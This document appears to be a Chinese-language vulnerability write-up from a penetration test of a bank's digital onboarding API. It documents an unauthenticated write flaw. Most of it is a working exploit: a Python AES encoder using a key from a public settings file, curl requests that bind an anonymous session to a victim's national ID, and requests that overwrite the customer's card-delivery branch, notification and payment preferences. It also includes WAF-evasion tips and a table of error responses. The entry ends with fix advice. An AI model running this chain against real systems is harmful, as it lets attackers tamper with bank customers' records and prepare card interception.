# 数字开户 onboarding：匿名向任意客户写 Personalizacion（未授权写入落库）

实测目标：`https://<HOST>/onboarding/api/v1.0/`（数字开户 onboarding SPA 后端，前置 F5 BIG-IP ASM）
性质：broken access control / unauthorized write。**不是参数回显**，是真实的 INSERT/UPDATE。

## 0. 漏洞本质

- `POST /onboarding/api/v1.0/personas/{id_persona}/personalizacion`
  既不要求认证，也不校验「路径 id_persona 是否等于当前 session-id 绑定的 persona」。
- 只要有一个与该 persona 绑定的会话，就能写入该客户的 onboarding 偏好：
  `numeroSucursal` / `nombreSucursal`（卡片投递网点）、`tipoNotificacion`、
  `formaDePago`、`vencimiento`。
- 会话本身也是匿名可得：`POST /onboarding/api/v1.0/consulta-oferta`
  会按 body 里提交的 DNI 解析出 id_persona 并把调用方的自造 session-id 登记绑定到该人
  （已知 DNI 即可，无需账号/短信/密码）。
- 落库证据不靠回显（接口返回 201 空体），靠**服务端侧差分**：
  写入前 `PUT /personas/sucursal` 报 500「personalizacion is null」，写入后同一请求变 204。

> 与既有条目的区别：
> - `hacetecliente-onboarding-session-persona-binding-hijack-sufa`（kb id 624）只到
>   `/biometria/{id}/documentos/sufa` 的**读/归属校验旁路**；
> - `hacetecliente-onboarding-personas-idor-session-mint-pii-enum`（kb id 598）是
>   `GET /personas/{id}` 的**未授权读 PII**；
> - 本条是**未授权写**：数据被服务端解密并持久化，影响客户的办卡偏好与通知渠道。

## 1. 前置条件

- 目标公网可达；无需任何账号 / Cookie / Authorization / token。
- 匿名可读 `/onboarding/assets/environment-specific-settings/settings.json`，取 `leds`。
- 信封：`key = SHA-256(leds)`，`IV` 为 16 字节随机数的 **32 位 hex**，
  密文为 `base64(AES-256-CBC-PKCS7(明文))`，拼接成 `IVhex + base64`。
- 已知一个真实客户的 8 位 DNI。
- 只用一个 `curl --noproxy '*'` 发请求（F5 按 TLS 指纹重置 python/urllib；
  代理会返回假页面造成假 200/假 500）。全程限速 ≥2s。

## 2. 本地加解密

```python
# enc.py 用法: python3 enc.py "<leds>" "<明文>"
import hashlib, base64, os, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

PASS = sys.argv[1]

def enc(v):
    key = hashlib.sha256(PASS.encode()).digest()
    iv = os.urandom(16)
    p = padding.PKCS7(128).padder()
    d = p.update(v.encode()) + p.finalize()
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return iv.hex() + base64.b64encode(e.update(d) + e.finalize()).decode()

print(enc(sys.argv[2]))
```

解密响应：前 32 字符是 IV 的 hex，其余 base64 解码后 AES-256-CBC 解密再去 PKCS7。

## 3. 第一步：匿名建会话并绑定到目标 DNI

```bash
SID=$(uuidgen)
curl -sS --noproxy '*' -i -X POST \
  "https://<HOST>/onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999" \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID" \
  --data-binary "{\"numero_documento\":\"$(python3 enc.py "$LEDS" '<DNI>')\",\"email\":\"$(python3 enc.py "$LEDS" 'zz@example.com')\",\"telefono\":{\"numero\":\"$(python3 enc.py "$LEDS" '1155000000')\"}}"
```

实测：`HTTP 200`，响应含 `id_session`；解密响应中的 `id_persona`，
再 `GET /onboarding/api/v1.0/personas/<ID_PERSONA>` 可解出与该 DNI 一致的真实姓名/生日/住址
（即会话确实绑到了这家客户，而不是新建了一个空 lead）。

## 4. 第二步：取基线（证明此前的确没有 Personalizacion 行）

```bash
curl -sS --noproxy '*' -i -X PUT \
  "https://<HOST>/onboarding/api/v1.0/personas/sucursal" \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID" \
  --data-binary '{"codigo":1}'
```

实测回显（500 / 约 512B）：

```json
{"detalle":"Cannot invoke \"com...infrastructure.repository.entities.Personalizacion.setNombreSucursal(String)\" because \"personalizacion\" is null"}
```

含义：该 persona 尚无 Personalizacion 行；这条 NPE 就是后面用来判定「写进去了没有」的标尺。

## 5. 第三步：未授权写入（4 个字段为 AES 信封）

```bash
curl -sS --noproxy '*' -i -X POST \
  "https://<HOST>/onboarding/api/v1.0/personas/<ID_PERSONA>/personalizacion" \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID" \
  --data-binary "{\"incluyeTc\":true,\"formaDePago\":\"Total\",\"tipoNotificacion\":\"$(python3 enc.py "$LEDS" 'Electronico')\",\"numeroSucursal\":\"$(python3 enc.py "$LEDS" '3')\",\"nombreSucursal\":\"$(python3 enc.py "$LEDS" 'Haedo')\",\"vencimiento\":\"$(python3 enc.py "$LEDS" '24')\",\"incluyeTdVirtual\":true}"
```

实测：`HTTP/1.1 201 Created`，`Content-Length: 0`（空响应体是正常的，不代表失败）。

## 6. 第四步：落库确证（重放 sucursal）

```bash
curl -sS --noproxy '*' -i -X PUT \
  "https://<HOST>/onboarding/api/v1.0/personas/sucursal" \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID" \
  --data-binary '{"codigo":1}'
```

实测：`HTTP/1.1 204 No Content`。
NPE 消失 ⇒ 第 5 步的 Personalizacion 行确实已落库，并且 `sucursal` 更新逻辑真的把它读出来参与了写入。

**阴性对照**（必须做，否则 204 可能无说服力）：
换一个未写过 personalizacion 的 persona，同一会话/新会话执行第 6 步，
间隔 25s 连打两次，均应保持 `500 ... "personalizacion" is null`。
若对照也返回 204，说明该 persona 本来就有行，判据失效。

## 7. 跨 persona 写入（同一 session 换路径 id）

用一条已绑定 persona A 的 session，直接把路径换成 persona B 投同样的信封：

- `POST /personas/<B>/personalizacion` → `201 Created`
- 随后 B 的 `PUT /personas/sucursal {"codigo":4}` → `204`

说明写入侧不校验「路径 persona == 会话 persona」。
注意写入链路是**异步落库**：B 上出现的行可能与前一次投递存在时序交叉，
要做「干净复跑」（每次新 UUID、投写后等 ≥10s 再复读）才可把「跨 persona 写入」作为独立结论上报。

## 8. 契约边界与常见误判

| 现象 | 判读 |
|---|---|
| `9819B text/html`「Solicitud Rechazada」 | F5 ASM 按 URL×方法拦截，不是接口不存在；换方法/路径再试 |
| 不带 `session-id` 头 | `400 / 0B` |
| `session-id` = 随机未登记 UUID | `500`「No se encontró sesión para el token indicado」 |
| 明文短值（如直接把 `3` 塞进去） | `500`「begin 32, end 1, length 1」（StringIndexOutOfBounds）→ 反证服务端确在解密该字段 |
| `PUT sucursal {"codigo":9999}` | `404`「No se encontró la sucursal para el código '9999'」 |
| `PUT sucursal {"codigo":0}` | `500`「'codigo' debe ser mayor que '0'」 |
| 只看到 201 空体 | 不能单独定论，必须做第 4/6 步的差分复读 |
| `GET /personas/{id}` 能读到受害人 | 是已有条目 kb 598 的读面，不代表本条的写面 |

## 9. 影响与处置

- 影响：知道一个 DNI 就能改写该客户 onboarding 阶段的**卡片投递网点、通知方式、
  缴费方式与有效期**。属于业务数据完整性破坏，也是后续社会工程/卡片拦截类攻击的前置。
- 处置：复现后把字段回写为原值；不要把写入口当作伪造收件地址的可用手段。
- 修复建议：写接口必须校验 session 绑定 persona == 路径 persona，
  且要求该 persona 处于「已认证 onboarding 会话」状态（不能是匿名 consulta-oferta 产生的绑定）。

## 10. 证据落盘

原始请求/响应：`/opt/artex/data/tasks/3/i7763/`
（`a1_co_syn1.*`、`a2_persona_syn1.*`、`b0_put_suc_baseline.*`、`b1_post_pers_P1.*`、
`b2_put_suc_after_pers.*`、`d1_co_syn3.*`、`f1_post_pers_S3_self.*`、`f2_put_suc_S3_c4.*`、
`h2_put_QA_baseline.*`、`h5_put_CTL_baseline.*`、`h7_put_CTL_no_write.*`、`log.jsonl`）